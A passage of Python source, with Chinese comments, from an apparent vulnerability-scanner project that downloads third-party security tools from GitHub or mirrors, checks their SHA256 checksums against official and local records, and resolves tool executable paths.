    """镜像前缀列表（TOOL_DOWNLOAD_MIRRORS，逗号分隔；镜像 URL=前缀+原始完整 GitHub URL）。"""
    from vulnclaw.config.settings import settings as _st
    raw = str(getattr(_st, "tool_download_mirrors", "") or "")
    return [m.strip().rstrip("/") for m in raw.split(",") if m.strip()]


def _tp_candidate_urls(url: str) -> list:
    """候选下载源：直连在前，镜像按配置顺序追加。"""
    urls = [url]
    for m in _tp_mirrors():
        cand = m + "/" + url
        if cand not in urls:
            urls.append(cand)
    return urls


def _tp_is_connect_error(e: Exception) -> bool:
    """连接级失败（超时/重置/拒连/DNS）判定——这类失败按"源"标记跳过；HTTP 4xx/5xx 是 URL 级问题不标记。"""
    import urllib.error as _uerr
    if isinstance(e, _uerr.HTTPError):
        return False
    if isinstance(e, (TimeoutError, ConnectionError, socket.timeout)):
        return True
    reason = getattr(e, "reason", None)
    if isinstance(reason, (TimeoutError, ConnectionError, OSError)):
        return True
    text = str(e).lower()
    return any(k in text for k in (
        "timed out", "timeout", "connection reset", "connection refused",
        "unreachable", "getaddrinfo failed", "temporary failure",
        "10054", "10060", "10013",
    ))


def _tp_fetch_text(url: str, timeout: int = 30) -> Optional[str]:
    """拉取小文本（checksums 等）：走候选源（直连+镜像），全部失败返回 None（软失败）。"""
    import urllib.request
    for cand in _tp_candidate_urls(url):
        try:
            req = urllib.request.Request(cand, headers={"User-Agent": _TP_UA})
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                return resp.read().decode("utf-8", errors="replace")
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            continue
    return None


# 只对确认发布 <repo>_<ver>_checksums.txt 的官方源做硬校验
# （2026-09-05 实测：PD/ffuf 命名正确；trivy 该命名 404，tomnomnom/gau 不发布 → 均不硬校验）
_TP_CHECKSUM_OWNERS = {"projectdiscovery", "ffuf"}


def _tp_checksum_url(tool: dict) -> Optional[str]:
    owner = tool.get("owner", "")
    if owner not in _TP_CHECKSUM_OWNERS:
        return None
    repo, ver = tool["repo"], tool["ver"]
    return (
        f"https://github.com/{owner}/{repo}/releases/download/"
        f"v{ver}/{repo}_{ver}_checksums.txt"
    )


def _tp_verify_archive_checksum(archive: Path, tool: dict, asset_name: str) -> str:
    """官方 checksums 硬校验。

    返回 ""（校验通过）或软告警文案（官方无 checksums/拉取失败/无条目 → 放行并提示）；
    哈希不匹配 → raise ValueError（硬拒装，防投毒/损坏）。
    """
    csum_url = _tp_checksum_url(tool)
    if not csum_url:
        return "该工具官方未发布 checksums，改用本地 manifest 比对"
    text = _tp_fetch_text(csum_url)
    if not text:
        return "官方 checksums 拉取失败，跳过本轮硬校验（仍记入本地 manifest 比对）"
    want = None
    aname = (asset_name or archive.name).lower()
    for line in text.splitlines():
        parts = line.split()
        if len(parts) >= 2 and parts[1].lstrip("*").lower() == aname:
            want = parts[0].lower()
            break
    if not want:
        return f"官方 checksums 中无 {aname} 条目，跳过硬校验"
    import hashlib
    h = hashlib.sha256()
    with open(archive, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    got = h.hexdigest()
    if got != want:
        raise ValueError(
            f"SHA256 与官方不符，已拒装（可能被篡改/损坏）：官方 {want[:16]}… / 实际 {got[:16]}…"
        )
    return ""


def _tp_api_assets(owner: str, repo: str, ver: str) -> list:
    """GitHub API 拉取 release assets（仅直连 api.github.com，尽力而为）。"""
    import urllib.request
    api = f"https://api.github.com/repos/{owner}/{repo}/releases/tags/v{ver}"
    req = urllib.request.Request(
        api, headers={"User-Agent": _TP_UA, "Accept": "application/vnd.github+json"}
    )
    with urllib.request.urlopen(req, timeout=settings.http_connect_timeout) as resp:
        return (json.loads(resp.read().decode("utf-8")) or {}).get("assets", []) or []


def _tp_api_asset_url(tool: dict) -> Optional[str]:
    """固定 URL 失败的兜底：按当前平台提示词从 API assets 里挑匹配资产（防上游改 Release 命名结构）。"""
    try:
        assets = _tp_api_assets(tool["owner"], tool["repo"], tool["ver"])
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        return None
    os_key = _tp_os_key()
    arch = _tp_arch_suffix()
    os_hints = {"win": ("windows",), "linux": ("linux",),
                "darwin": ("macos", "darwin", "mac")}[os_key]
    arch_hints = {"amd64": ("amd64", "x86_64", "64bit"), "arm64": ("arm64", "aarch64"),
                  "386": ("386", "i386")}[arch]
    best, best_score = None, -1
    for a in assets:
        n = str(a.get("name") or "").lower()
        if not n.endswith((".zip", ".tar.gz", ".tgz")):
            continue
        if "checksums" in n or ".sbom" in n or n.endswith(".json"):
            continue
        if not any(h in n for h in os_hints):
            continue
        if not any(h in n for h in arch_hints):
            continue
        score = sum(1 for h in os_hints if h in n) + sum(1 for h in arch_hints if h in n)
        if score > best_score:
            best, best_score = a.get("browser_download_url"), score
    return best


def _tp_release_url(tool: dict) -> tuple[str, str]:
    """返回 (download_url, archive_ext)。ext 不带点，如 'zip' / 'tar.gz'。"""
    owner = tool["owner"]
    repo = tool["repo"]
    ver = tool["ver"]
    os_key = _tp_os_key()
    arch = _tp_arch_suffix()

    # -------- projectdiscovery 统一命名 --------
    if owner == "projectdiscovery":
        # 例: https://github.com/projectdiscovery/nuclei/releases/download/v3.3.8/nuclei_3.3.8_windows_amd64.zip
        os_name = {"win": "windows", "linux": "linux", "darwin": "macOS"}[os_key]
        ext = "zip" if os_key == "win" else "zip"  # PD 全平台 zip
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}_{ver}_{os_name}_{arch}.{ext}"
        )
        return url, ext

    # -------- ffuf --------
    if owner == "ffuf":
        # 例: https://github.com/ffuf/ffuf/releases/download/v2.1.0/ffuf_2.1.0_windows_amd64.zip
        os_name = {"win": "windows", "linux": "linux", "darwin": "darwin"}[os_key]
        ext = "zip" if os_key in ("win", "darwin") else "tar.gz"
        if os_key == "darwin":
            # ffuf 把 darwin 两类拆开
            url = (
                f"https://github.com/{owner}/{repo}/releases/download/"
                f"v{ver}/{repo}_{ver}_{os_name}_{arch}.zip"
            )
        else:
            url = (
                f"https://github.com/{owner}/{repo}/releases/download/"
                f"v{ver}/{repo}_{ver}_{os_name}_{arch}.{ext}"
            )
        return url, ext

    # -------- tomnomnom 系 --------
    # 见 docs/records/incidents/2026-09-17-tomnomnom-branch-deleted.md —— 本分支曾以"只服务
    #   assetfinder"为由被误删：**该判断是错的** —— `waybackurls` 的 owner 同样是 tomnomnom，
    #   删掉它会让 waybackurls 的下载 URL 规则失效（被 tests/test_tool_health.py::
    #   test_waybackurls_tomnomnom_rule 当场抓住）。本分支按 {repo} 拼 URL、**与具体工具无关**，
    #   属通用规则：assetfinder 下线完全不影响它 ⇒ 恢复。
    # 2026-10-15 移除 mhmdiaa 系分支（原 waybackrobots）—— 该工具已从治目与全部清单删除，
    #   本分支全仓零引用（THIRDPARTY_TOOLS 无条目、无测试覆盖）⇒ 一并删除。
    #   命名规律留存备查：<repo>-v<ver>-<os>-<arch>.<ext>（版本号带 v 前缀，与下系不同）。

    if owner == "tomnomnom":
        # 命名规律：<repo>-<os>-<arch>-<ver>.<ext>
        # ⚠️ 扩展名**随工具/版本而变**，实测（GitHub API 核对 2026-09-17）：
        #   waybackurls 0.1.0 → .tgz（该工具已退役，但此路径仍被 tests/test_tool_health.py::test_waybackurls_tomnomnom_rule 钉住）
        #   unfurl      0.4.3 → .zip   （较新版本已改为 zip）
        #   anew        0.1.1 → .zip
        # 故不能写死 tgz —— 写死会让 unfurl/anew 下载 404。
        _ext = "zip" if repo in ("unfurl", "anew") else "tgz"
        os_name = {"win": "windows", "linux": "linux", "darwin": "darwin"}[os_key]
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}-{os_name}-{arch}-{ver}.{_ext}"
        )
        return url, ("zip" if _ext == "zip" else "tar.gz")

    # -------- trivy --------
    if owner == "aquasecurity":
        # 例: https://github.com/aquasecurity/trivy/releases/download/v0.59.1/trivy_0.59.1_windows-64bit.zip
        if os_key == "win":
            bits_suffix = "64bit" if arch == "amd64" else arch
            url = (
                f"https://github.com/{owner}/{repo}/releases/download/"
                f"v{ver}/{repo}_{ver}_windows-{bits_suffix}.zip"
            )
            return url, "zip"
        if os_key == "darwin":
            mac_arch = "ARM64" if arch == "arm64" else "64bit"
            url = (
                f"https://github.com/{owner}/{repo}/releases/download/"
                f"v{ver}/{repo}_{ver}_macOS-{mac_arch}.tar.gz"
            )
            return url, "tar.gz"
        bits_suffix = "64bit" if arch == "amd64" else arch
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}_{ver}_Linux-{bits_suffix}.tar.gz"
        )
        return url, "tar.gz"

    # -------- lc/gau --------
    if owner == "lc":
        # 例: https://github.com/lc/gau/releases/download/v2.0.9/gau_2.0.9_windows_amd64.zip
        os_name = {"win": "windows", "linux": "linux", "darwin": "macOS"}[os_key]
        ext = "zip" if os_key == "win" else "tar.gz"
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}_{ver}_{os_name}_{arch}.{ext}"
        )
        return url, ext

    # -------- jaeles-project/gospider --------
    if owner == "jaeles-project":
        # 实际资产命名: <repo>_v<ver>_<os>_<arch>.zip（os=windows, arch=x86_64/386/arm64）
        os_name = "windows" if os_key == "win" else ("linux" if os_key == "linux" else "macos")
        arch_name = ("x86_64" if arch == "amd64" else arch)
        ext = "zip"
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}_v{ver}_{os_name}_{arch_name}.{ext}"
        )
        return url, ext

    raise ValueError(f"未实现 {tool['name']} 的下载 URL 规则")


def _tp_progress(rep: str, downloaded: int, total: int | None) -> None:
    if total:
        pct = downloaded * 100 // total
        bar = "#" * (pct // 4) + "-" * (25 - pct // 4)
        mb = f"{downloaded / 1024 / 1024:5.1f}MB / {total / 1024 / 1024:5.1f}MB"
        sys.stdout.write(f"\r  [{bar}] {pct:3d}%  {mb}  {rep}")
    else:
        mb = f"{downloaded / 1024 / 1024:5.1f}MB"
        sys.stdout.write(f"\r  {mb}  {rep}")
    sys.stdout.flush()


def _tp_fetch(url: str, dest: Path, timeout: int) -> None:
    """单次下载尝试（成功写满 dest；失败可能留下半截文件，由调用方清理）。"""
    import urllib.request
    # 加 UA，否则一些 GitHub asset CDN 会 403
    req = urllib.request.Request(url, headers={"User-Agent": _TP_UA})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        total = resp.headers.get("Content-Length")
        total_i = int(total) if total and total.isdigit() else None
        done = 0
        chunk = 64 * 1024
        with open(dest, "wb") as f:
            while True:
                buf = resp.read(chunk)
                if not buf:
                    break
                f.write(buf)
                done += len(buf)
                _tp_progress(url.rsplit("/", 1)[-1][:28], done, total_i)
    sys.stdout.write("\n")
    sys.stdout.flush()


def _tp_download(url: str, dest: Path, tool_label: str, timeout: int = 60) -> str:
    """多候选（直连+镜像）+ 有限轮退避重试的下载入口。

    - 每轮遍历全部候选源，连接级失败的源本进程内标死（后续工具不再撞墙）；
    - 每次失败清理半截文件；
    - 返回实际下载成功的 URL；全部失败 raise RuntimeError。
    """
    from vulnclaw.config.settings import settings as _st
    import time as _time
    attempts = max(1, int(getattr(_st, "tool_download_retries", 3) or 3))
    total_cands = len(_tp_candidate_urls(url))
    last_err: Exception | None = None
    for attempt in range(attempts):
        cands = [c for c in _tp_candidate_urls(url) if c not in _TP_DEAD_CANDIDATES]
        if not cands:
            break
        for cand in cands:
            try:
                _tp_fetch(cand, dest, timeout)
                return cand
            except Exception as e:  # noqa: BLE001
                last_err = e
                if _tp_is_connect_error(e):
                    _TP_DEAD_CANDIDATES.add(cand)
                try:
                    dest.unlink()
                except OSError:
                    pass
                sys.stdout.write("\n")
                sys.stdout.flush()
        if attempt < attempts - 1:
            _time.sleep(0.5 * (attempt + 1))
    raise RuntimeError(
        f"{tool_label}: {attempts} 轮 × {total_cands} 个下载源全部失败: {last_err}"
    )


def _tp_extract(archive: Path, dest_dir: Path, bin_src_name: str, bin_dest: Path) -> None:
    """从压缩包里只挑出可执行文件 -> bin_dest。"""
    name = archive.name.lower()
    import tarfile
    import zipfile

    matched: Path | None = None
    if name.endswith(".zip"):
        with zipfile.ZipFile(archive, "r") as zf:
            for info in zf.infolist():
                leaf = os.path.basename(info.filename.replace("\\", "/"))
                if leaf == bin_src_name:
                    with zf.open(info) as src, open(bin_dest, "wb") as dst:
                        shutil.copyfileobj(src, dst)
                    matched = bin_dest
                    break
    else:
        # tar.gz / .tgz
        mode = "r:gz"
        with tarfile.open(archive, mode) as tf:
            for member in tf.getmembers():
                leaf = os.path.basename(member.name.replace("\\", "/"))
                if leaf == bin_src_name and member.isfile():
                    src_obj = tf.extractfile(member)
                    if src_obj is None:
                        continue
                    with open(bin_dest, "wb") as dst:
                        shutil.copyfileobj(src_obj, dst)
                    matched = bin_dest
                    break

    if matched is None:
        raise FileNotFoundError(
            f"压缩包里没找到 {bin_src_name}，请检查该版本 Release 结构是否变化: {archive}"
        )
    try:
        if os.name != "nt":
            os.chmod(bin_dest, 0o755)
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        audit_suppressed()




def _sha256_file(path: Path) -> str:
    import hashlib
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def _load_tool_manifest(third_dir: Path) -> dict:
    mf = third_dir / "tool_manifest.json"
    if not mf.exists():
        return {}
    try:
        import json as _json
        return _json.loads(mf.read_text(encoding="utf-8"))
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        return {}


def _record_tool_manifest(third_dir: Path, name: str, ver: str, dest_file: Path) -> None:
    """记录已装工具 SHA256 到 manifest；同版本 hash 变化时告警（防替换/防损坏）。"""
    import json as _json
    try:
        cur = _sha256_file(dest_file)
    except OSError:
        return
    mf = third_dir / "tool_manifest.json"
    data = _load_tool_manifest(third_dir)
    prev = data.get(name)
    if prev and prev.get("ver") == ver and prev.get("sha256") and prev["sha256"] != cur:
        logger.warning(
            f"⚠️ [工具校验] {name} v{ver} 与上次安装的 SHA256 不一致（文件可能被替换/损坏）；"
            f"上次 {prev['sha256'][:16]}… / 本次 {cur[:16]}…"
        )
    data[name] = {"ver": ver, "sha256": cur}
    try:
        mf.write_text(_json.dumps(data, indent=2, ensure_ascii=False), encoding="utf-8")
    except OSError:
        audit_suppressed()




def plan_tool_install() -> list:
    """工具体检（只检查不下载）：返回 thirdparty/ 下缺失的工具清单。

    判定缺失：目标二进制不存在，或存在但 < 100KB（残留/损坏文件）。
    """
    from vulnclaw.config.settings import settings as _st

    third_dir = Path(_st.thirdparty_dir)
    os_key = _tp_os_key()
    missing = []
    for tool in THIRDPARTY_TOOLS:
        bin_name = tool["bin"][os_key]
        dest = third_dir / bin_name
        if not dest.exists() or dest.stat().st_size < 100 * 1024:
            missing.append(tool)
    return missing


def _github_reachable(timeout: int = 5) -> bool:
    """快速连通性预检：GitHub 不通时跳过自动安装（避免每次扫描空等超时）。"""
    import urllib.request
    try:
        req = urllib.request.Request(
            "https://github.com", method="HEAD",
            headers={"User-Agent": "VULNCLAW-tool-health/0.1"},
        )
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status < 500
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        return False


def _mirror_reachable(timeout: int = 3) -> bool:
    """镜像前缀连通性预检：GitHub 直连不可达但镜像可用时，仍尝试自动安装（经镜像下载）。"""
    mirrors = _tp_mirrors()
    if not mirrors:
        return False
    import urllib.request
    for m in mirrors[:3]:
        try:
            req = urllib.request.Request(m, method="HEAD", headers={"User-Agent": _TP_UA})
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                if resp.status < 500:
                    return True
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            continue
    return False


def ensure_thirdparty_tools(auto_install: bool | None = None) -> tuple:
    """扫描/启动前的工具体检入口。

    语义（尽力而为）：
      - 无缺失 → (0, 0)，零开销返回
      - 有缺失且 auto_install（默认取 settings.tool_auto_install）→ 尝试自动下载；
        GitHub 不可达 / 下载失败 → 打警告继续，绝不阻塞扫描
      - auto_install=False → 只提示手动 setup --download-thirdparty

    返回: (ok_count, fail_count)
    """
    from vulnclaw.config.settings import settings as _st

    auto = _st.tool_auto_install if auto_install is None else auto_install
    missing = plan_tool_install()
    if not missing:
        return 0, 0
    names = ", ".join(t["name"] for t in missing)
    logger.info(f"🛠️ [工具体检] 缺失 {len(missing)} 个第三方工具: {names}")
    if not auto:
        logger.info(
            "🛠️ [工具体检] TOOL_AUTO_INSTALL=false，跳过自动安装；可手动: "
            "python scan.py setup --download-thirdparty"
        )
        return 0, len(missing)
    if not _github_reachable() and not _mirror_reachable():
        logger.warning(
            "🛠️ [工具体检] GitHub 直连与镜像均不可达，跳过自动安装（扫描继续，可稍后手动补齐）"
        )
        return 0, len(missing)
    try:
        ok, fail = download_thirdparty_tools(only_missing=True, update_nuclei_templates=False)
        logger.info(f"🛠️ [工具体检] 自动安装完成: 成功 {ok} / 失败 {fail}（失败项自动降级）")
        return ok, fail
    except Exception as e:  # noqa: BLE001
        logger.warning(f"🛠️ [工具体检] 自动安装异常（忽略，继续扫描）: {e}")
        return 0, len(missing)


def download_thirdparty_tools(
    only_missing: bool = True,
    update_nuclei_templates: bool = True,
) -> tuple[int, int]:
    """
    下载/补齐 thirdparty/ 下的二进制工具。

    参数:
        only_missing: True = 只下缺失的；False = 强制重下（升级版本用）
        update_nuclei_templates: 下完 nuclei 后是否跑 `nuclei -update-templates`

    返回: (ok_count, fail_count)
    """
    import subprocess
    import tempfile

    third_dir = Path(settings.thirdparty_dir)
    third_dir.mkdir(parents=True, exist_ok=True)
    os_key = _tp_os_key()

    ok = 0
    fail = 0

    print("=" * 68)
    print(f"📦 VULNCLAW 第三方工具自动下载（平台={os_key}/{_tp_arch_suffix()}）")
    print(f"   目标目录: {third_dir}")
    print(f"   模式: {'只补齐缺失项' if only_missing else '全部重新下载（版本强制对齐）'}")
    print("=" * 68)

    with tempfile.TemporaryDirectory(prefix="vulnclaw_setup_") as tmp:
        tmpdir = Path(tmp)
        for tool in THIRDPARTY_TOOLS:
            name = tool["name"]
            bin_name = tool["bin"][os_key]
            dest_file = third_dir / bin_name
            if only_missing and dest_file.exists() and dest_file.stat().st_size > 100 * 1024:
                print(f"\n✅ {name:<20s} 已存在，跳过（{dest_file}）")
                ok += 1
                continue

            try:
                url, ext = _tp_release_url(tool)
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                fail += 1
                print(f"\n❌ {name:<20s} URL 生成失败: {e}")
                continue

            archive_path = tmpdir / f"{name}-{tool['ver']}.{ext}"
            asset_name = url.rsplit("/", 1)[-1]
            print(f"\n⬇️  {name:<20s} v{tool['ver']}  {url}")
            try:
                _tp_download(url, archive_path, f"{name} v{tool['ver']}")
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                # 兜底①：GitHub API 按资产名挑匹配平台的文件（防上游改 Release 命名结构）
                alt = _tp_api_asset_url(tool)
                if not alt:
                    fail += 1
                    print(f"   ❌ 失败: {e}")
                    continue
                alt_ext = "zip" if alt.lower().endswith(".zip") else "tar.gz"
                archive_path = tmpdir / f"{name}-{tool['ver']}.{alt_ext}"
                asset_name = alt.rsplit("/", 1)[-1]
                print(f"   ↻ 固定链接失败（{e}），API 兜底: {asset_name}")
                try:
                    _tp_download(alt, archive_path, f"{name} v{tool['ver']}")
                except Exception as e2:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                    fail += 1
                    print(f"   ❌ 失败: {e2}")
                    continue
            # 兜底②：官方 checksums 硬校验（拉不到→软告警放行；不匹配→拒装防投毒）
            try:
                cnote = _tp_verify_archive_checksum(archive_path, tool, asset_name=asset_name)
                if cnote:
                    print(f"   ⚠️  {cnote}")
            except ValueError as e:
                fail += 1
                print(f"   ❌ {e}")
                if archive_path.exists():
                    try:
                        archive_path.unlink()
                    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                        audit_suppressed()
                continue
            try:
                print(f"   ✔ 下载完成 ({archive_path.stat().st_size / 1024 / 1024:.2f} MB)")
                print(f"   🗜  提取 {bin_name} -> {dest_file}")
                _tp_extract(archive_path, tmpdir, bin_name, dest_file)
                ok += 1
                # 方案②：SHA256 记录到 manifest（同版本重下时 hash 变化会告警）
                _record_tool_manifest(third_dir, name, tool["ver"], dest_file)
                # 清缓存，避免后续 get_tool_path 还认为它不存在
                _TOOL_CACHE.pop(name, None)
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                fail += 1
                print(f"   ❌ 失败: {e}")
                if archive_path.exists():
                    try:
                        archive_path.unlink()
                    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                        audit_suppressed()
                continue

    # -------- nuclei -update-templates（可选，默认开） --------
    nuclei_bin = third_dir / "nuclei.exe" if os_key == "win" else third_dir / "nuclei"
    if update_nuclei_templates and nuclei_bin.exists():
        print("\n🧬 调用 nuclei -update-templates 拉取最新官方模板（1~3 分钟）…")
        try:
            cp = subprocess.run(
                [str(nuclei_bin), "-update-templates"],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                timeout=settings.external_tool_timeout,
            )
            tail = "\n".join(cp.stdout.splitlines()[-6:]) if cp.stdout else ""
            if cp.returncode == 0:
                print(f"   ✅ nuclei 模板更新成功\n{tail}")
            else:
                print(f"   ⚠️  nuclei 模板更新非 0 退出（exit={cp.returncode}），可之后手动再跑：\n"
                      f"      {nuclei_bin} -update-templates\n{tail}")
        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            print(f"   ⚠️  nuclei -update-templates 调用失败（{e}）；请之后手动执行。")

    print("=" * 68)
    print(f"📊 下载完成：成功 {ok} / 失败 {fail}")
    if fail == 0:
        print("✅ 全部就绪。现在可以直接： python scan.py scan -t https://example.com")
    else:
        print("ℹ️  失败项会自动降级；可重跑 setup --download-thirdparty（会只补缺失的，很快）。")
        if not _tp_mirrors():
            print("   国内网络可在 .env 设 TOOL_DOWNLOAD_MIRRORS=https://gh-proxy.com/,https://ghproxy.net/ 启用镜像加速（逗号分隔多个）。")
    print("=" * 68)
    return ok, fail


#: 必须强制指向**项目 venv 自带解释器**的工具名。
#: 这些不是"外部工具"，走 PATH 可能命中另一个 Python 环境
#: （2026-10-06 实测：`get_tool_path('python')` 命中过
#: `workbuddy\binaries\python\3.14.3\python.EXE` —— 那是**另一个环境**，
#: site-packages 不同 ⇒ 难以定位的诡异问题）。
#: 代码内部起子进程应直接用 `sys.executable`，此处只服务治理层/工具清单。
_INTERPRETER_ALIASES = frozenset({"python", "python3", "py"})


def _interpreter_bin_dir() -> Optional[str]:
    """返回当前解释器所在环境的可执行文件目录，找不到返回 None。

    - venv（Windows）：`<venv>\\Scripts`
    - venv（POSIX）：`<venv>/bin`
    - 非 venv：返回 None（避免把系统全局工具误判成"项目工具已就绪"）

    ⚠️ 必须判 venv —— 否则系统 Python 下会返回 `C:\\Windows\\System32` 之类，
    把无关的系统可执行文件误认为项目依赖已就绪。
    """
    try:
        exe = sys.executable
    except Exception:  # noqa: BLE001 - 极端情况下 sys.executable 可能不可用
        return None
    if not exe:
        return None

    base = os.path.dirname(os.path.abspath(exe))
    if not base or not os.path.isdir(base):
        return None

    venv_markers = (
        os.path.join(os.path.dirname(base), "pyvenv.cfg"),  # <venv>/pyvenv.cfg
        os.path.join(base, "pyvenv.cfg"),                   # 少数布局
    )
    is_venv = any(os.path.exists(m) for m in venv_markers)
    if not is_venv and os.path.basename(base) not in ("Scripts", "bin"):
        return None
    return base


def get_tool_path(tool_name: str) -> Optional[str]:
    """解析工具的可执行文件路径。查找优先级：

    1. **解释器类工具**（`python`/`python3`/`py`）→ 项目 venv 自带解释器
       （必须先于 PATH，否则会命中另一个 Python 环境）；
    2. `PATH`（尊重用户显式指定）；
    3. **项目 venv 的 `Scripts`/`bin`**（2026-10-06 补齐，见下）；
    4. `thirdparty/`（含别名与目录型分发）。

    2026-10-06 P0 闭环：原实现只有 ①②④，**完全不查 venv**，
    导致 `pip install` 装进 venv 的工具全部不可见。实测
    `venv/Scripts/semgrep.exe` 存在而 `get_tool_path('semgrep')` 返回 None
    ⇒ SAST 能力恒为 0（且日志打 ✅，属"✅ 型静默失能"）。
    同型受害者：pip-audit / ruff / mypy / pytest 等**凡是 pip 装的**。
    """
    global _TOOL_CACHE_STAMP
    _stamp = tool_env_fingerprint()
    if _stamp != _TOOL_CACHE_STAMP:
        # 目录 mtime 变了（新拷入/删除工具）⇒ 缓存整体作废（含负结果）。
        # 这样「运行期新增工具」立即可见，无需重启进程。
        if _TOOL_CACHE_STAMP is not None:
            logger.debug(
                f"🔄 工具目录已变化（{_TOOL_CACHE_STAMP} → {_stamp}），工具路径缓存失效"
            )
        _TOOL_CACHE.clear()
        _TOLD_MISSING.clear()
        _TOOL_CACHE_STAMP = _stamp
    if tool_name in _TOOL_CACHE:
        return _TOOL_CACHE[tool_name]

    scripts_dir = _interpreter_bin_dir()

    # ① 解释器类工具：强制指向项目 venv
    if tool_name.lower() in _INTERPRETER_ALIASES and scripts_dir:
        for nm in ("python.exe", "python"):
            c0 = os.path.join(scripts_dir, nm)
            if os.path.exists(c0):
                _TOOL_CACHE[tool_name] = c0
                return c0

    # ② PATH
    path = shutil.which(tool_name)
    if path:
        _TOOL_CACHE[tool_name] = path
        return path

    # ③ 项目 venv 的 Scripts/bin（pip 装的东西都在这）
    if scripts_dir:
        for ext in (".exe", ".cmd", ".bat", ""):
            cand = os.path.join(scripts_dir, tool_name + ext)
            if os.path.exists(cand):
                _TOOL_CACHE[tool_name] = cand
                return cand

    # 工具名别名（2026-09-07）：Windows 下 sqlmap 是 Python 包，无 sqlmapapi 可执行文件，
    # 真实入口为 thirdparty/sqlmap/sqlmapapi.py；别名命中后 _invoke 会自动前置 python。
    _tool_aliases = {
        "sqlmapapi": os.path.join("sqlmap", "sqlmapapi.py"),
        # 2026-10-24 新增（外部扫描器接入）：两者都是 .bat 包装脚本，
        # 而下方 thirdparty 分支只试 <name>.exe（third_exe），不试 .bat
        # ⇒ 必须走别名表，否则 tool_available 恒 False、调用静默空转。
        "ysoserial": "ysoserial.bat",   # 内部用系统 JRE 跑 ysoserial-all.jar
        "zap": "zap-cli.bat",           # 转发到 thirdparty/ZAP_2.17.0/zap.bat
    }
    _alias_path = _tool_aliases.get(tool_name)
    if _alias_path:
        _ap = os.path.join(settings.thirdparty_dir, _alias_path)
        if os.path.exists(_ap):
            _TOOL_CACHE[tool_name] = _ap
            return _ap

    third = os.path.join(settings.thirdparty_dir, tool_name)
    if os.path.isdir(third):
        # 目录型分发（如 thirdparty/sqlmap/sqlmap.py）：定位内部可执行/脚本
        for cand in (
            os.path.join(third, tool_name + ".py"),
            os.path.join(third, tool_name + ".exe"),
            os.path.join(third, tool_name),
        ):
            if os.path.exists(cand):
                _TOOL_CACHE[tool_name] = cand
                return cand
    elif os.path.exists(third):
        _TOOL_CACHE[tool_name] = third
        return third

    if os.name == 'nt':
        third_exe = third + '.exe'
        if os.path.exists(third_exe):
            _TOOL_CACHE[tool_name] = third_exe
            return third_exe

    _TOOL_CACHE[tool_name] = None
    # 缺失时只提示一次，避免日志刷屏
    if tool_name not in _TOLD_MISSING:
        _TOLD_MISSING.add(tool_name)
        logger.info(
            f"💡 工具 '{tool_name}' 未在系统 PATH 或 thirdparty/ 中找到。"
            f"如需补齐，运行：{THIRDPARTY_SETUP_HINT}"
        )
    return None


def tool_exists(name: str) -> bool:
    return get_tool_path(name) is not None


# ============================================================
# 其他工具函数
# ============================================================
def resolve_hostnames(domains: List[str]) -> Dict[str, List[str]]:
    result = {}
    for domain in domains:
        try:
            ips = socket.gethostbyname_ex(domain)[2]
            result[domain] = ips
        except socket.gaierror:
            result[domain] = []
        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug(f"解析 {domain} 失败: {e}")
            result[domain] = []
    return result


def detect_waf(headers: Dict, body: str) -> Optional[str]:
    """检测 WAF（**委托到唯一实现**，不在此维护第二份签名表）。

    ⚠️ 2026-11-02 审计修正：本函数与 `engines/base.py::BaseEngine._detect_waf_sync`
    曾经是**两套并存的 WAF 签名表**，且两处行为不一致：

      · 本函数签名是 `(headers, body)` —— 方向是对的（吃 headers），
        但全仓**0 个调用点** ⇒ 纯死代码；
      · `base.py` 那份签名是 `(resp_text)` —— 不吃 headers，
        而签名表里有一批条目**本身就是响应头名**（`cf-ray` / `X-Sucuri-ID` /
        `X-Iinfo` …）⇒ 那些头名永远匹配不到正文 ⇒ Sucuri/Imperva/Akamai
        这批"只靠响应头自报家门"的 WAF 全部漏检。

    处置：**不删本函数、也不给它硬找调用点**，而是让它委托到 `base.py` 的
    唯一实现。理由：
      ① 删除会让下游 fork / 插件 / 测试里潜在的调用方直接 ImportError；
      ② 给死代码硬塞调用点等于为了"消除死代码告警"而制造一条并不需要的链路；
      ③ 委托 = 一个实现 + 一个薄包装，签名表只维护一份（这才是"声明≠接线"的正确修法）。

    注意：本函数是**同步**的（历史签名），而 `base.py` 的实现是 async —— 所以不能
    直接 await。这里复用它的**同步内核** `_detect_waf_sync`（那才是真正做匹配的部分）。
    """
    try:
        from vulnclaw.engines.base import BaseEngine

        # ⚠️ 2026-11-02 实测修正：**不能** `object.__new__(BaseEngine)` ——
        # BaseEngine 是 ABC（`class BaseEngine(ABC)`，有抽象方法 `check`），
        # 那样会 `TypeError: Can't instantiate abstract class BaseEngine`。
